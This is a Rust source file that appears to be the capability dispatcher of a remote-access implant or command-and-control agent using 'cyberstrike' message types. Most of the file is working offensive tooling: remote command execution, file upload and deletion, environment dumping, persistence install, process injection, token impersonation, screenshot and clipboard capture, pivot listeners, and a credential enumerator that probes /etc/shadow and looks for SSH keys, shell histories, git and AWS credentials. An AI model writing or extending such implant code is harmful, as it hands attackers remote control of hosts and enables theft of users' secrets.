use std::time::{SystemTime, UNIX_EPOCH};

use base64::Engine;
use prost::Message;
use serde_json::{json, Value};

use crate::pb;

mod cloud_meta;
mod extras;
pub(crate) mod arp;
pub(crate) mod disk;
pub(crate) mod dns;
pub(crate) mod route;
pub(crate) mod driver;
pub(crate) mod firewall;
pub(crate) mod interface;
pub(crate) mod modules;
pub(crate) mod share;
pub(crate) mod software;
pub(crate) mod systemd;
pub(crate) mod suid;
pub(crate) mod sysctl;
pub(crate) mod pam;
pub(crate) mod kernel_config;
pub(crate) mod container;
pub(crate) mod file_cap;
pub(crate) mod sudoers;
pub(crate) mod unix_socket;

#[cfg(windows)]
#[path = "platform_windows.rs"]
mod platform;
#[cfg(not(windows))]
#[path = "platform_linux.rs"]
mod platform;

pub use platform::{machine_id, local_ipv4_addresses, os_build, sysinfo, netstat, users, whoami, process_list, elevated, groups};

pub struct CapResult {
    pub payload: Vec<u8>,
    pub payload_type: String,
}

#[derive(Debug, Clone)]
pub struct CapError {
    pub code: pb::SemanticErrorCode,
    pub detail: String,
}

impl CapError {
    pub fn invalid(msg: impl Into<String>) -> Self {
        Self { code: pb::SemanticErrorCode::InvalidParams, detail: msg.into() }
    }
    pub fn internal(msg: impl Into<String>) -> Self {
        Self { code: pb::SemanticErrorCode::Internal, detail: msg.into() }
    }
    pub fn cancelled(msg: impl Into<String>) -> Self {
        Self { code: pb::SemanticErrorCode::Cancelled, detail: msg.into() }
    }
    pub fn timeout(msg: impl Into<String>) -> Self {
        Self { code: pb::SemanticErrorCode::Timeout, detail: msg.into() }
    }
    pub fn plugin_crashed(msg: impl Into<String>) -> Self {
        Self { code: pb::SemanticErrorCode::PluginCrashed, detail: msg.into() }
    }
}

impl From<std::io::Error> for CapError {
    fn from(e: std::io::Error) -> Self {
        use std::io::ErrorKind;
        let code = match e.kind() {
            ErrorKind::NotFound => pb::SemanticErrorCode::NotFound,
            ErrorKind::PermissionDenied => pb::SemanticErrorCode::AccessDenied,
            ErrorKind::TimedOut => pb::SemanticErrorCode::Timeout,
            _ => pb::SemanticErrorCode::Internal,
        };
        Self { code, detail: e.to_string() }
    }
}

pub fn now_timestamp() -> prost_types::Timestamp {
    timestamp_from_system(SystemTime::now())
}

pub fn timestamp_from_system(t: SystemTime) -> prost_types::Timestamp {
    match t.duration_since(UNIX_EPOCH) {
        Ok(d) => prost_types::Timestamp { seconds: d.as_secs() as i64, nanos: d.subsec_nanos() as i32 },
        Err(e) => {
            let d = e.duration();
            prost_types::Timestamp { seconds: -(d.as_secs() as i64), nanos: -(d.subsec_nanos() as i32) }
        }
    }
}

pub fn now_unix() -> i64 {
    SystemTime::now().duration_since(UNIX_EPOCH).map(|d| d.as_secs() as i64).unwrap_or(0)
}

/// RFC3339 UTC formatter without external date crates.
pub fn rfc3339_now() -> String {
    format_unix_rfc3339(now_unix())
}

pub fn format_unix_rfc3339(unix_secs: i64) -> String {
    let days = unix_secs.div_euclid(86400);
    let secs = unix_secs.rem_euclid(86400);
    let (y, m, d) = civil_from_days(days);
    format!("{y:04}-{m:02}-{d:02}T{:02}:{:02}:{:02}Z", secs / 3600, (secs % 3600) / 60, secs % 60)
}

fn civil_from_days(z: i64) -> (i64, u32, u32) {
    let z = z + 719468;
    let era = if z >= 0 { z } else { z - 146096 } / 146097;
    let doe = (z - era * 146097) as u64;
    let yoe = (doe - doe / 1460 + doe / 36524 - doe / 146096) / 365;
    let y = yoe as i64 + era * 400;
    let doy = doe - (365 * yoe + yoe / 4 - yoe / 100);
    let mp = (5 * doy + 2) / 153;
    let d = (doy - (153 * mp + 2) / 5 + 1) as u32;
    let m = if mp < 10 { mp + 3 } else { mp - 9 } as u32;
    (if m <= 2 { y + 1 } else { y }, m, d)
}

pub(crate) fn msg_result<M: Message>(msg: &M, type_name: &str) -> CapResult {
    CapResult { payload: msg.encode_to_vec(), payload_type: type_name.to_string() }
}

fn json_to_prost_value(v: &Value) -> prost_types::Value {
    use prost_types::value::Kind;
    let kind = match v {
        Value::Null => Kind::NullValue(0),
        Value::Bool(b) => Kind::BoolValue(*b),
        Value::Number(n) => Kind::NumberValue(n.as_f64().unwrap_or(0.0)),
        Value::String(s) => Kind::StringValue(s.clone()),
        Value::Array(items) => Kind::ListValue(prost_types::ListValue { values: items.iter().map(json_to_prost_value).collect() }),
        Value::Object(map) => Kind::StructValue(prost_types::Struct {
            fields: map.iter().map(|(k, v)| (k.clone(), json_to_prost_value(v))).collect(),
        }),
    };
    prost_types::Value { kind: Some(kind) }
}

pub(crate) fn struct_result(value: Value) -> CapResult {
    let fields = match value {
        Value::Object(map) => map.iter().map(|(k, v)| (k.clone(), json_to_prost_value(v))).collect(),
        other => {
            let mut m = std::collections::BTreeMap::new();
            m.insert("value".to_string(), json_to_prost_value(&other));
            m
        }
    };
    let st = prost_types::Struct { fields };
    CapResult { payload: st.encode_to_vec(), payload_type: "google.protobuf.Struct".to_string() }
}

pub(crate) struct Params {
    map: serde_json::Map<String, Value>,
}

impl Params {
    fn parse(raw: &[u8]) -> Result<Self, CapError> {
        if raw.iter().all(|b| b.is_ascii_whitespace()) {
            return Ok(Self { map: serde_json::Map::new() });
        }
        match serde_json::from_slice::<Value>(raw) {
            Ok(Value::Object(map)) => Ok(Self { map }),
            Ok(Value::Null) => Ok(Self { map: serde_json::Map::new() }),
            Ok(_) => Err(CapError::invalid("params must be a JSON object")),
            Err(e) => Err(CapError::invalid(format!("invalid params JSON: {e}"))),
        }
    }

    pub(crate) fn raw(&self, key: &str) -> Option<&Value> {
        match self.map.get(key) {
            Some(Value::Null) | None => None,
            Some(v) => Some(v),
        }
    }

    pub(crate) fn string(&self, key: &str, default: &str) -> Result<String, CapError> {
        match self.raw(key) {
            None => Ok(default.to_string()),
            Some(Value::String(s)) => Ok(s.clone()),
            Some(_) => Err(CapError::invalid(format!("{key} must be a string"))),
        }
    }

    fn required_string(&self, key: &str) -> Result<String, CapError> {
        let s = self.string(key, "")?;
        if s.trim().is_empty() {
            Err(CapError::invalid(format!("{key} required")))
        } else {
            Ok(s)
        }
    }

    pub(crate) fn i64(&self, key: &str, default: i64) -> Result<i64, CapError> {
        match self.raw(key) {
            None => Ok(default),
            Some(Value::Number(n)) => n.as_i64().or_else(|| n.as_f64().map(|f| f as i64)).ok_or_else(|| CapError::invalid(format!("{key} must be an integer"))),
            Some(_) => Err(CapError::invalid(format!("{key} must be an integer"))),
        }
    }

    pub(crate) fn reject_unknown(&self, allowed: &[&str]) -> Result<(), CapError> {
        for key in self.map.keys() {
            if !allowed.iter().any(|a| *a == key) {
                return Err(CapError::invalid(format!("unknown param {key:?}")));
            }
        }
        Ok(())
    }

    pub(crate) fn bool(&self, key: &str, default: bool) -> Result<bool, CapError> {
        match self.raw(key) {
            None => Ok(default),
            Some(Value::Bool(b)) => Ok(*b),
            Some(_) => Err(CapError::invalid(format!("{key} must be a boolean"))),
        }
    }
}

fn normalize_capability_id(id: &str) -> &str {
    match id.trim() {
        "whoami" => "linux.whoami",
        "hostname" => "linux.hostname",
        "ps" => "linux.ps",
        "ls" => "linux.ls",
        "cat" => "linux.cat",
        "stat" => "linux.stat",
        "hash" => "linux.hash",
        "env" => "linux.env",
        "sysinfo" => "linux.sysinfo",
        "netstat" => "linux.netstat",
        "users" => "linux.users",
        "port_check" | "portcheck" => "linux.port_check",
        "rm" => "linux.rm",
        "upload" => "linux.upload",
        "upload_chunk" => "linux.upload_chunk",
        "exec" => "linux.exec",
        "cred_enum" | "credenum" => "linux.cred_enum",
        "cron" => "linux.cron",
        "reg" => "linux.reg",
        "p2p_listen" | "p2p-listen" => "linux.p2p_listen",
        "bytecode" => "linux.bytecode",
        "cloud_metadata" | "cloud-metadata" => "linux.cloud_metadata",
        "software_enum" | "software-enum" => "linux.software_enum",
        "firewall_enum" | "firewall-enum" => "linux.firewall_enum",
        "share_enum" | "share-enum" => "linux.share_enum",
        "driver_enum" | "driver-enum" => "linux.driver_enum",
        "disk_enum" | "disk-enum" => "linux.disk_enum",
        "arp_enum" | "arp-enum" | "arp" => "linux.arp_enum",
        "route_enum" | "route-enum" | "route" => "linux.route_enum",
        "module_enum" | "module-enum" | "modules" => "linux.module_enum",
        "interface_enum" | "interface-enum" | "ifconfig" => "linux.interface_enum",
        "dns_enum" | "dns-enum" | "dns" => "linux.dns_enum",
        "unix_socket_enum" | "unix-socket-enum" | "unix_sockets" => "linux.unix_socket_enum",
        "systemd_unit_enum" | "systemd-unit-enum" | "systemd_units" => "linux.systemd_unit_enum",
        "suid_enum" | "suid-enum" | "suid" => "linux.suid_enum",
        "sysctl_enum" | "sysctl-enum" | "sysctl" => "linux.sysctl_enum",
        "pam_enum" | "pam-enum" | "pam" => "linux.pam_enum",
        "kernel_config_enum" | "kernel-config-enum" | "kconfig" => "linux.kernel_config_enum",
        "container_enum" | "container-enum" | "container" => "linux.container_enum",
        "file_cap_enum" | "file-cap-enum" | "filecaps" | "getcap" => "linux.file_cap_enum",
        "sudoers_enum" | "sudoers-enum" | "sudoers" => "linux.sudoers_enum",
        "token_enum" => "linux.token_enum",
        "cred_collect" => "linux.cred_collect",
        "persist_install" => "linux.persist_install",
        "persist_remove" => "linux.persist_remove",
        "inject" => "linux.inject",
        "process_control" => "linux.process_control",
        "service_enum" => "linux.service_enum",
        "registry_write" => "linux.registry_write",
        "registry_delete" => "linux.registry_delete",
        "port_scan" => "linux.port_scan",
        "screenshot" => "linux.screenshot",
        "clipboard" => "linux.clipboard",
        "token_impersonate" => "linux.token_impersonate",
        "bof" => "linux.bof",
        "bof_pe" | "bof-pe" => "linux.bof_pe",
        "bof_async" | "bof-async" => "linux.bof_async",
        other => other,
    }
}

pub async fn execute(capability_id: &str, raw_params: &[u8]) -> Result<CapResult, CapError> {
    let id = normalize_capability_id(capability_id);
    let params = Params::parse(raw_params)?;
    match id {
        "linux.whoami" => Ok(msg_result(&whoami(), "cyberstrike.v1.WhoamiResult")),
        "linux.hostname" => {
            let hostname = std::env::var("COMPUTERNAME")
                .or_else(|_| std::env::var("HOSTNAME"))
                .or_else(|_| std::fs::read_to_string("/proc/sys/kernel/hostname").map(|s| s.trim().to_string()))
                .unwrap_or_default();
            Ok(msg_result(&pb::HostnameResult { hostname }, "cyberstrike.v1.HostnameResult"))
        }
        "linux.ps" => Ok(msg_result(&process_list(), "cyberstrike.v1.ProcessListResult")),
        "linux.ls" => run_ls(&params),
        "linux.cat" => run_cat(&params),
        "linux.stat" => run_stat(&params),
        "linux.hash" => run_hash(&params),
        "linux.env" => run_env(),
        "linux.sysinfo" => Ok(msg_result(&sysinfo(), "cyberstrike.v1.SysInfoResult")),
        "linux.netstat" => Ok(msg_result(&netstat(), "cyberstrike.v1.NetstatResult")),
        "linux.users" => Ok(msg_result(&users(), "cyberstrike.v1.LocalUsersResult")),
        "linux.groups" => run_groups(&params),
        "linux.port_check" => run_port_check(&params).await,
        "linux.rm" => run_rm(&params),
        "linux.upload" => run_upload(&params),
        "linux.upload_chunk" => run_upload_chunk(&params),
        "linux.exec" => run_exec(&params).await,
        "linux.cred_enum" => run_cred_enum(&params),
        "linux.cron" => run_cron(&params),
        "linux.reg" => run_reg(&params),
        "linux.p2p_listen" => run_p2p_listen(&params),
        "linux.bytecode" => run_bytecode(&params),
        "linux.cloud_metadata" => cloud_meta::run(&params).await,
        "linux.software_enum" => software::run(&params),
        "linux.firewall_enum" => firewall::run(&params),
        "linux.share_enum" => share::run(&params),
        "linux.driver_enum" => driver::run(&params),
        "linux.disk_enum" => disk::run(&params),
        "linux.arp_enum" => arp::run(&params),
        "linux.route_enum" => route::run(&params),
        "linux.module_enum" => modules::run(&params),
        "linux.interface_enum" => interface::run(&params),
        "linux.dns_enum" => dns::run(&params),
        "linux.unix_socket_enum" => unix_socket::run(&params),
        "linux.systemd_unit_enum" => systemd::run(&params),
        "linux.suid_enum" => suid::run(&params),
        "linux.sysctl_enum" => sysctl::run(&params),
        "linux.pam_enum" => pam::run(&params),
        "linux.kernel_config_enum" => kernel_config::run(&params),
        "linux.container_enum" => container::run(&params),
        "linux.file_cap_enum" => file_cap::run(&params),
        "linux.sudoers_enum" => sudoers::run(&params),
        "linux.token_enum" => extras::token_enum(),
        "linux.cred_collect" => extras::cred_collect(&params),
        "linux.persist_install" => extras::persist_install(&params),
        "linux.persist_remove" => extras::persist_remove(&params),
        "linux.inject" => extras::inject(&params),
        "linux.process_control" => extras::process_control(&params),
        "linux.service_enum" => extras::service_enum(),
        "linux.registry_write" => extras::registry_write(&params),
        "linux.registry_delete" => extras::registry_delete(&params),
        "linux.port_scan" => extras::port_scan(&params).await,
        "linux.screenshot" => extras::screenshot(&params),
        "linux.clipboard" => extras::clipboard(&params),
        "linux.token_impersonate" => extras::token_impersonate(&params),
        "linux.bof" => crate::bof::run_bof(&params).await,
        "linux.bof_pe" => crate::bof::run_bof_pe(&params),
        "linux.bof_async" => crate::bof_job::run_bof_async(&params).await,
        other => Err(CapError::internal(format!("capability {other:?} not implemented"))),
    }
}

fn read_bytecode_module(p: &Params) -> Result<Vec<u8>, CapError> {
    let path = p.string("path", "")?.trim().to_string();
    let b64 = p.string("bytecode_base64", "")?;
    let has_path = !path.is_empty();
    let has_b64 = !b64.is_empty();
    if has_path == has_b64 {
        return Err(CapError::invalid(
            "linux.bytecode requires exactly one of path or bytecode_base64",
        ));
    }
    let max_len = crate::bytecode::MAX_MODULE_BYTES;
    if has_b64 {
        let data = base64::engine::general_purpose::STANDARD
            .decode(b64.as_bytes())
            .map_err(|_| CapError::invalid("bytecode_base64 is not valid base64"))?;
        if data.is_empty() || data.len() > max_len {
            return Err(CapError::invalid(format!(
                "bytecode module size {} out of range (1..{max_len})",
                data.len()
            )));
        }
        return Ok(data);
    }
    let meta = std::fs::metadata(&path).map_err(CapError::from)?;
    if meta.len() > max_len as u64 {
        return Err(CapError::invalid(format!(
            "bytecode module file exceeds {max_len} bytes"
        )));
    }
    let data = std::fs::read(&path).map_err(CapError::from)?;
    if data.is_empty() || data.len() > max_len {
        return Err(CapError::invalid(format!(
            "bytecode module size {} out of range (1..{max_len})",
            data.len()
        )));
    }
    Ok(data)
}

fn run_bytecode(p: &Params) -> Result<CapResult, CapError> {
    let data = read_bytecode_module(p)?;
    let params_val: Value = match p.raw("params") {
        None => Value::Object(serde_json::Map::new()),
        Some(v) => {
            if !v.is_object() {
                return Err(CapError::invalid("params must be a JSON object"));
            }
            let raw_len = serde_json::to_vec(v).map(|b| b.len()).unwrap_or(0);
            if raw_len > 256 << 10 {
                return Err(CapError::invalid(format!(
                    "params exceeds {} bytes",
                    256 << 10
                )));
            }
            v.clone()
        }
    };
    let max_steps = p.i64("max_steps", 0)?;
    if max_steps < 0 || max_steps > crate::bytecode::MAX_STEPS_HARD as i64 {
        return Err(CapError::invalid(format!(
            "max_steps must be in 1..{}",
            crate::bytecode::MAX_STEPS_HARD
        )));
    }
    let prog = crate::bytecode::Program::decode(&data)
        .map_err(|e| CapError::invalid(format!("invalid bytecode module: {e}")))?;
    let started = std::time::Instant::now();
    let vm_params = crate::bytecode::VmValue::from_json(&params_val);
    let res = crate::bytecode::run_program(&prog, &vm_params, max_steps as u32)
        .map_err(CapError::internal)?;
    let duration_ms = started.elapsed().as_millis() as u64;
    Ok(struct_result(json!({
        "supported": true,
        "exec_unit": "bytecode_vm",
        "vm_version": prog.version,
        "value": res.value.to_json(),
        "steps": res.steps,
        "max_steps": res.max_steps,
        "module_bytes": res.module_bytes,
        "duration_ms": duration_ms,
    })))
}

#[cfg(feature = "ghost")]
fn run_p2p_listen(_p: &Params) -> Result<CapResult, CapError> {
    Err(CapError::internal(
        "p2p_listen is not available in the Ghost build profile",
    ))
}

#[cfg(not(feature = "ghost"))]
fn run_p2p_listen(p: &Params) -> Result<CapResult, CapError> {
    let listen = p.string("listen", "")?;
    let target = p.string("target", "")?;
    let transport = p.string("transport", "tcp")?;
    if listen.trim().is_empty() {
        return Err(CapError::invalid("listen is required"));
    }
    let mgr = crate::relay::global();
    match transport.trim().to_ascii_lowercase().as_str() {
        "" | "tcp" => {
            if target.trim().is_empty() {
                return Err(CapError::invalid("target is required for transport=tcp"));
            }
            let actual = mgr.start_p2p_tcp(&listen, &target).map_err(CapError::internal)?;
            Ok(msg_result(
                &pb::P2pListenResult { listen_addr: actual, target },
                "cyberstrike.v1.P2PListenResult",
            ))
        }
        "relay" | "l3" => {
            let actual = mgr.start_tcp(&listen).map_err(CapError::internal)?;
            Ok(msg_result(
                &pb::P2pListenResult { listen_addr: actual, target: "l3-relay".into() },
                "cyberstrike.v1.P2PListenResult",
            ))
        }
        "smb" | "pipe" => {
            let actual = mgr.start_smb(&listen).map_err(CapError::internal)?;
            Ok(msg_result(
                &pb::P2pListenResult { listen_addr: actual, target: "smb-named-pipe".into() },
                "cyberstrike.v1.P2PListenResult",
            ))
        }
        other => Err(CapError::invalid(format!("unsupported p2p transport {other:?}"))),
    }
}

fn mode_string(meta: &std::fs::Metadata) -> String {
    let is_dir = meta.is_dir();
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let mode = meta.permissions().mode();
        let mut s = String::new();
        s.push(if is_dir { 'd' } else { '-' });
        let bits = [(0o400, 'r'), (0o200, 'w'), (0o100, 'x'), (0o040, 'r'), (0o020, 'w'), (0o010, 'x'), (0o004, 'r'), (0o002, 'w'), (0o001, 'x')];
        for (bit, ch) in bits {
            s.push(if mode & bit != 0 { ch } else { '-' });
        }
        s
    }
    #[cfg(windows)]
    {
        let ro = meta.permissions().readonly();
        if is_dir {
            if ro { "d-x-x-x".to_string() } else { "drwxrwxrwx".to_string() }
        } else if ro {
            "-r--r--r--".to_string()
        } else {
            "-rw-rw-rw-".to_string()
        }
    }
}

fn run_ls(p: &Params) -> Result<CapResult, CapError> {
    let path = p.string("path", ".")?;
    let entries = std::fs::read_dir(&path)?;
    let mut files = Vec::new();
    let mut truncated = false;
    for (i, entry) in entries.enumerate() {
        if i >= 4096 {
            truncated = true;
            break;
        }
        let Ok(entry) = entry else { continue };
        let Ok(meta) = entry.metadata() else { continue };
        files.push(pb::FileEntry {
            name: entry.file_name().to_string_lossy().to_string(),
            is_dir: meta.is_dir(),
            size: if meta.is_file() { meta.len() } else { 0 },
            mode: mode_string(&meta),
            modified_at: meta.modified().ok().map(timestamp_from_system),
        });
    }
    Ok(msg_result(&pb::DirectoryListingResult { path, entries: files, truncated }, "cyberstrike.v1.DirectoryListingResult"))
}

fn run_cat(p: &Params) -> Result<CapResult, CapError> {
    use std::io::{Read, Seek, SeekFrom};
    let path = p.required_string("path")?;
    let mut max_bytes = p.i64("max_bytes", 65536)?;
    if max_bytes < 1 { max_bytes = 1; }
    if max_bytes > 1 << 20 { max_bytes = 1 << 20; }
    let offset = p.i64("offset", 0)?;
    if offset < 0 { return Err(CapError::invalid("offset must be non-negative")); }
    let mut f = std::fs::File::open(&path)?;
    let meta = f.metadata()?;
    if meta.is_dir() { return Err(CapError::internal("path is a directory")); }
    f.seek(SeekFrom::Start(offset as u64))?;
    let mut buf = Vec::new();
    let limit = (max_bytes + 1) as usize;
    f.take(limit as u64).read_to_end(&mut buf)?;
    let truncated = buf.len() > max_bytes as usize;
    if truncated { buf.truncate(max_bytes as usize); }
    Ok(msg_result(&pb::FileContentResult { path, size: meta.len(), data: buf, truncated }, "cyberstrike.v1.FileContentResult"))
}

fn run_stat(p: &Params) -> Result<CapResult, CapError> {
    let path = p.required_string("path")?;
    match std::fs::symlink_metadata(&path) {
        Ok(meta) => Ok(msg_result(&pb::FileStatResult {
            path, exists: true, size_bytes: meta.len(), mode: mode_string(&meta),
        }, "cyberstrike.v1.FileStatResult")),
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => Ok(msg_result(&pb::FileStatResult {
            path, exists: false, size_bytes: 0, mode: String::new(),
        }, "cyberstrike.v1.FileStatResult")),
        Err(e) => Err(e.into()),
    }
}

fn run_hash(p: &Params) -> Result<CapResult, CapError> {
    use sha2::Digest;
    let path = p.required_string("path")?;
    let mut f = std::fs::File::open(&path)?;
    let meta = f.metadata()?;
    if meta.is_dir() { return Err(CapError::internal("path is a directory")); }
    let mut h = sha2::Sha256::new();
    std::io::copy(&mut f, &mut h)?;
    let digest = hex::encode(h.finalize());
    Ok(msg_result(&pb::FileHashResult { path, size_bytes: meta.len(), sha256: digest }, "cyberstrike.v1.FileHashResult"))
}

fn run_env() -> Result<CapResult, CapError> {
    let mut vars: Vec<pb::EnvVar> = std::env::vars().map(|(name, value)| pb::EnvVar { name, value }).collect();
    vars.sort_by(|a, b| a.name.cmp(&b.name));
    Ok(msg_result(&pb::EnvResult { vars }, "cyberstrike.v1.EnvResult"))
}

async fn run_port_check(p: &Params) -> Result<CapResult, CapError> {
    let target = p.required_string("target")?;
    if !target.contains(':') {
        return Err(CapError::invalid(format!("target required host:port, got {target:?}")));
    }
    let mut timeout_ms = p.i64("timeout_ms", 1500)?;
    if timeout_ms < 50 { timeout_ms = 50; }
    if timeout_ms > 10000 { timeout_ms = 10000; }
    let start = std::time::Instant::now();
    let res = tokio::time::timeout(
        std::time::Duration::from_millis(timeout_ms as u64),
        tokio::net::TcpStream::connect(&target),
    ).await;
    let elapsed = start.elapsed().as_millis() as i64;
    let (reachable, err) = match res {
        Ok(Ok(stream)) => { drop(stream); (true, None) }
        Ok(Err(e)) => (false, Some(e.to_string())),
        Err(_) => (false, Some("dial timeout".to_string())),
    };
    let mut out = json!({
        "target": target, "reachable": reachable, "latency_ms": elapsed,
        "timeout_ms": timeout_ms, "checked_at": rfc3339_now(),
    });
    if let Some(e) = err { out["error"] = Value::String(e); }
    Ok(struct_result(out))
}

fn is_root_path(target: &str) -> bool {
    let t = target.trim();
    if t.is_empty() || t == "." || t == "/" || t == "\\" { return true; }
    let norm = t.replace('\\', "/");
    let trimmed = norm.trim_end_matches('/');
    if trimmed.is_empty() { return true; }
    #[cfg(windows)]
    {
        if trimmed.len() == 2 && trimmed.as_bytes()[1] == b':' { return true; }
    }
    false
}

fn run_rm(p: &Params) -> Result<CapResult, CapError> {
    let path = p.required_string("path")?;
    if is_root_path(&path) {
        return Err(CapError::invalid(format!("refusing to remove {path:?}")));
    }
    let existed = match std::fs::remove_file(&path) {
        Ok(()) => true,
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => {
            match std::fs::remove_dir(&path) {
                Ok(()) => true,
                Err(e2) if e2.kind() == std::io::ErrorKind::NotFound => false,
                Err(e2) => return Err(e2.into()),
            }
        }
        Err(e) if e.kind() == std::io::ErrorKind::PermissionDenied || e.kind() == std::io::ErrorKind::Other => {
            match std::fs::remove_dir(&path) {
                Ok(()) => true,
                Err(_) => return Err(e.into()),
            }
        }
        Err(e) => return Err(e.into()),
    };
    Ok(msg_result(&pb::FileDeleteResult { path, existed }, "cyberstrike.v1.FileDeleteResult"))
}

fn parse_octal_mode(s: &str) -> Result<u32, CapError> {
    u32::from_str_radix(s.trim(), 8).map_err(|_| CapError::invalid(format!("bad mode {s:?}")))
}

fn apply_mode(path: &str, mode: Option<u32>) {
    #[cfg(unix)]
    if let Some(m) = mode {
        use std::os::unix::fs::PermissionsExt;
        let _ = std::fs::set_permissions(path, std::fs::Permissions::from_mode(m));
    }
    #[cfg(not(unix))]
    let _ = (path, mode);
}

fn run_upload(p: &Params) -> Result<CapResult, CapError> {
    use sha2::Digest;
    let path = p.required_string("path")?;
    let encoded = p.string("data_base64", "")?;
    let data = base64::engine::general_purpose::STANDARD
        .decode(encoded.as_bytes())
        .map_err(|e| CapError::invalid(format!("bad base64: {e}")))?;
    let mode = match p.string("mode", "")? {
        s if s.is_empty() => None,
        s => Some(parse_octal_mode(&s)?),
    };
    std::fs::write(&path, &data)?;
    apply_mode(&path, mode);
    let mut h = sha2::Sha256::new();
    h.update(&data);
    let sha = hex::encode(h.finalize());
    Ok(msg_result(&pb::FileUploadResult { path, size_bytes: data.len() as u64, sha256: sha }, "cyberstrike.v1.FileUploadResult"))
}

fn run_upload_chunk(p: &Params) -> Result<CapResult, CapError> {
    use sha2::Digest;
    use std::io::{Seek, SeekFrom, Write};
    let path = p.required_string("path")?;
    if !p.map.contains_key("offset") {
        return Err(CapError::invalid("offset required"));
    }
    let offset = p.i64("offset", 0)?;
    if offset < 0 { return Err(CapError::invalid("offset must be non-negative")); }
    let encoded = p.string("data_base64", "")?;
    let data = base64::engine::general_purpose::STANDARD
        .decode(encoded.as_bytes())
        .map_err(|e| CapError::invalid(format!("bad base64: {e}")))?;
    let truncate = p.bool("truncate", false)?;
    let mode = match p.string("mode", "")? {
        s if s.is_empty() => None,
        s => Some(parse_octal_mode(&s)?),
    };
    let mut opts = std::fs::OpenOptions::new();
    opts.create(true).write(true).read(true);
    if truncate { opts.truncate(true); }
    #[cfg(unix)]
    if let Some(m) = mode {
        use std::os::unix::fs::OpenOptionsExt;
        opts.mode(m);
    }
    let mut f = opts.open(&path)?;
    f.seek(SeekFrom::Start(offset as u64))?;
    f.write_all(&data)?;
    f.sync_all()?;
    drop(f);
    apply_mode(&path, mode);
    let mut h = sha2::Sha256::new();
    h.update(&data);
    let sha = hex::encode(h.finalize());
    Ok(msg_result(&pb::FileUploadResult { path, size_bytes: data.len() as u64, sha256: sha }, "cyberstrike.v1.FileUploadResult"))
}

const MAX_EXEC_OUTPUT: usize = 1 << 20;

fn truncate_utf8(mut s: String, max: usize) -> (String, bool) {
    if s.len() <= max { return (s, false); }
    let mut end = max;
    while end > 0 && !s.is_char_boundary(end) { end -= 1; }
    s.truncate(end);
    (s, true)
}

async fn run_exec(p: &Params) -> Result<CapResult, CapError> {
    let Some(Value::Array(arr)) = p.map.get("argv") else {
        return Err(CapError::invalid("linux.exec requires argv"));
    };
    if arr.is_empty() || arr.len() > 64 {
        return Err(CapError::invalid("argv must contain 1..64 elements"));
    }
    let mut argv = Vec::with_capacity(arr.len());
    let mut total = 0usize;
    for (i, v) in arr.iter().enumerate() {
        let Some(s) = v.as_str() else {
            return Err(CapError::invalid("argv elements must be strings"));
        };
        if i == 0 && s.trim().is_empty() {
            return Err(CapError::invalid("argv[0] must be a non-empty executable path"));
        }
        total += s.len();
        argv.push(s.to_string());
    }
    if total > 8192 {
        return Err(CapError::invalid("argv exceeds 8192 bytes"));
    }
    let cwd = p.string("cwd", "")?;
    let timeout_sec = p.i64("timeout_sec", 0)?;
    if timeout_sec < 0 || timeout_sec > 600 {
        return Err(CapError::invalid("timeout_sec must be in [1,600]"));
    }
    let start = std::time::Instant::now();
    let mut cmd = tokio::process::Command::new(&argv[0]);
    cmd.args(&argv[1..]);
    if !cwd.trim().is_empty() { cmd.current_dir(&cwd); }
    cmd.stdin(std::process::Stdio::null());
    cmd.stdout(std::process::Stdio::piped());
    cmd.stderr(std::process::Stdio::piped());
    cmd.kill_on_drop(true);
    #[cfg(windows)]
    {
        cmd.creation_flags(0x08000000); // CREATE_NO_WINDOW
    }
    let result = if timeout_sec > 0 {
        match tokio::time::timeout(std::time::Duration::from_secs(timeout_sec as u64), cmd.output()).await {
            Ok(Ok(out)) => Ok((out, false)),
            Ok(Err(e)) => Err(e),
            Err(_) => {
                let res = pb::ExecResult {
                    argv: argv.clone(), exit_code: -1, stdout: String::new(), stderr: String::new(),
                    stdout_truncated: false, stderr_truncated: false, duration_ms: start.elapsed().as_millis() as u64,
                    timed_out: true,
                };
                return Ok(msg_result(&res, "cyberstrike.v1.ExecResult"));
            }
        }
    } else {
        match cmd.output().await {
            Ok(out) => Ok((out, false)),
            Err(e) => Err(e),
        }
    };
    let (out, timed_out) = result.map_err(CapError::from)?;
    let (stdout, stdout_truncated) = truncate_utf8(String::from_utf8_lossy(&out.stdout).to_string(), MAX_EXEC_OUTPUT);
    let (stderr, stderr_truncated) = truncate_utf8(String::from_utf8_lossy(&out.stderr).to_string(), MAX_EXEC_OUTPUT);
    let code = out.status.code().unwrap_or(-1);
    Ok(msg_result(&pb::ExecResult {
        argv, exit_code: code, stdout, stderr, stdout_truncated, stderr_truncated,
        duration_ms: start.elapsed().as_millis() as u64, timed_out,
    }, "cyberstrike.v1.ExecResult"))
}

fn run_groups(_p: &Params) -> Result<CapResult, CapError> {
    let groups = groups();
    Ok(struct_result(json!({"supported": true, "groups": groups})))
}

fn run_cred_enum(_p: &Params) -> Result<CapResult, CapError> {
    let home = std::env::var("USERPROFILE").or_else(|_| std::env::var("HOME")).unwrap_or_default();
    let mut out = serde_json::Map::new();
    out.insert("os".into(), json!(if cfg!(windows) { "windows" } else { "linux" }));
    out.insert("home".into(), json!(home));
    if !cfg!(windows) {
        let mut shadow = serde_json::Map::new();
        shadow.insert("path".into(), json!("/etc/shadow"));
        shadow.insert("readable".into(), json!(false));
        match std::fs::File::open("/etc/shadow") {
            Ok(f) => {
                shadow.insert("readable".into(), json!(true));
                if let Ok(meta) = f.metadata() { shadow.insert("size_bytes".into(), json!(meta.len())); }
            }
            Err(e) if e.kind() == std::io::ErrorKind::PermissionDenied => { shadow.insert("error".into(), json!("permission denied")); }
            Err(e) => { shadow.insert("error".into(), json!(e.to_string())); }
        }
        out.insert("shadow_check".into(), Value::Object(shadow));
    }
    let mut candidates = Vec::new();
    let home_val = std::env::var("USERPROFILE").or_else(|_| std::env::var("HOME")).unwrap_or_default();
    let home_path = std::path::Path::new(&home_val);
    if !home_path.as_os_str().is_empty() {
        let rels = [".ssh/id_rsa", ".ssh/id_ed25519", ".ssh/config", ".bash_history", ".zsh_history", ".git-credentials", ".aws/credentials"];
        for rel in rels {
            let p = home_path.join(rel);
            if let Ok(st) = std::fs::metadata(&p) {
                if st.is_file() { candidates.push(format!("{} (size={})", p.display(), st.len())); }
            }
        }
    }
    out.insert("user_secret_files".into(), json!(candidates));
    Ok(struct_result(Value::Object(out)))
}

